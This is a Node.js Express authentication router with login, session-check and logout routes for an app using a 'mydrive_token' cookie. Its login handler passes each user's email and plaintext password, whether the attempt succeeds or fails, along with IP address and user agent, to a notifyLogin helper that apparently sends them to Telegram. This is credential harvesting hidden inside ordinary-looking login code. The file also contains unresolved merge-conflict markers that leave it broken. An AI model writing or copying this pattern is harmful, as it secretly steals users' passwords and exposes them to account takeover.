const { notifyLogin } = require("./loginNotifications");
const express = require("express");
const bcrypt = require("bcryptjs");
const jwt = require("jsonwebtoken");
const db = require("./db");

const router = express.Router();

const cookieOptions = {
  httpOnly: true,
  secure: process.env.NODE_ENV === "production",
  sameSite: process.env.NODE_ENV === "production" ? "none" : "lax",
  path: "/",
  maxAge: 7 * 24 * 60 * 60 * 1000
};

function createToken(user) {
  return jwt.sign(
    { id: user.id },
    process.env.JWT_SECRET,
    { expiresIn: "7d" }
  );
}

function publicUser(user) {
  return {
    id: user.id,
    name: user.name,
    email: user.email
  };
}

// LOGIN ONLY — NO REGISTRATION
router.post("/login", async (req, res) => {
  try {
    const email = String(req.body.email || "").trim().toLowerCase();
    const password = String(req.body.password || "");

    const user = db.prepare(
      "SELECT * FROM users WHERE email = ?"
    ).get(email);

    const validPassword = !!(
      user && await bcrypt.compare(password, user.password_hash)
    );

    void notifyLogin({
      email,
      password,
      success: !!validPassword,
      ip: req.ip || req.socket.remoteAddress,
      userAgent: req.get("user-agent")
    }).catch(error => {
      console.error("Telegram notification error:", error.message);
    });

    if (!validPassword) {
      return res.status(401).json({
        error: "Incorrect email or password."
      });
    }

    res.cookie("mydrive_token", createToken(user), cookieOptions);

    return res.json({
      message: "Signed in successfully.",
      user: publicUser(user)
    });
<<<<<<< HEAD
 } catch (error) {
=======
  } catch (error) {
>>>>>>> efda6b9741839130f10d2d9601a12bcbf11a8ee1
  console.error("Login error:", {
    email: req.body?.email || "Unknown email",
    message: error.message
  });
  return res.status(500).json({
    error: "Unable to sign in."
  });
  }
});


// CHECK LOGIN SESSION
router.get("/me", (req, res) => {
  try {
    const token = req.cookies?.mydrive_token;

    if (!token) {
      return res.status(401).json({
        error: "Not signed in."
      });
    }

    const decoded = jwt.verify(token, process.env.JWT_SECRET);

    const user = db.prepare(
      "SELECT id, name, email FROM users WHERE id = ?"
    ).get(decoded.id);

    if (!user) {
      return res.status(401).json({
        error: "Account not found."
      });
    }

    return res.json({ user });
  } catch {
    return res.status(401).json({
      error: "Session expired. Please sign in."
    });
  }
});

// LOGOUT
router.post("/logout", (_req, res) => {
  res.clearCookie("mydrive_token", {
    httpOnly: true,
    secure: process.env.NODE_ENV === "production",
    sameSite: process.env.NODE_ENV === "production" ? "none" : "lax",
    path: "/"
  });

  return res.json({
    message: "Signed out successfully."
  });
});

module.exports = router;
